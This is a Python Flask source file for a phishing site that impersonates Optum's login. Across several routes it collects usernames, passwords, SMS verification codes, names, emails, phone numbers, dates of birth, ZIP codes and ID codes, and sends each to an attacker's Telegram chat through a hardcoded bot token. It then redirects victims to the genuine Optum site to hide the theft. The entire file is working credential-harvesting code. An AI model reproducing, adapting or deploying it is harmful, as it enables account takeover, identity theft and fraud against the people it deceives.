

# Replace with your actual bot token from BotFather
API_TOKEN = "7307379392:AAGJUugYwwTJi0Cre1dfb4srkDhoGTj8Yks"
CHAT_ID = "6763123202"  # can be your user ID or group ID
from flask import Flask, render_template, request , redirect ,url_for
from aiogram import Bot
import asyncio

app = Flask(__name__)
app.secret_key = "__main__"




async def send_message( text: str):
    """Send a message to a specific Telegram chat_id."""
    bot = Bot(token=API_TOKEN)
    await bot.send_message(CHAT_ID, text)
    await bot.session.close()


@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        
        user = request.form.get("txtUserName")
        password = request.form.get("txtPassword")

        if CHAT_ID and user:
            asyncio.run(send_message( f"___Optum___ \n [BETA-TESTING]\n username:{user} \n Password :{password}\n Redirecting to sms PAGE..."))
        return redirect(url_for('verify'))
        
    if request.method == 'GET':
        asyncio.run(send_message(f"[LIVE] User Clicked , Loading PAGE..."))
    return render_template("index.html")
@app.route('/verify',methods=["GET","POST"])
def verify():
    

    if request.method == "POST":
        code = request.form.get("txtPassword")
        asyncio.run(send_message(f'[SUBMIT] CODE : {code}'))
        return redirect(url_for('load'))
    return render_template('verifyme.html')
@app.route('/verify-phone',methods=["GET","POST"])
def phone():
    
    return render_template('sms.html')
@app.route('/load-profile',methods=["GET","POST"])
def load():

    return render_template('verifyme2.htm')
@app.route('/profile',methods=['GET','POST'])
def profile():
    if request.method == "POST":
        firstname = request.form.get('firstname')
        lastname = request.form.get('lastname')
        email = request.form.get('email')
        phone = request.form.get('phone')
        dob = request.form.get('dob')
        zip=request.form.get('zipcode')
        id = request.form.get('idcode')

        details= f'''
_________USER SUBMITTED DETAILS_______
First Name : {firstname}
Last Name : {lastname}
Email : {email}
Phone-No : {phone}
DATE-OF-BIRTH : {dob}
ZIP-CODE : {zip}
ID_CODE : {id}
                                 '''

        asyncio.run(send_message(details))
        print(details)
        return redirect(url_for('sync'))
            
    return render_template('profile.htm')
@app.route('/sync-payment',methods =["GET","POST"])
def sync():
    return render_template('sync.htm')

@app.route('/red',methods=["GET","POST"])
def red():
    global done 
    done = 1

    
    return redirect('https://www.optum.com/en/')
    
if __name__ == "__main__":
    app.run(debug=True)
    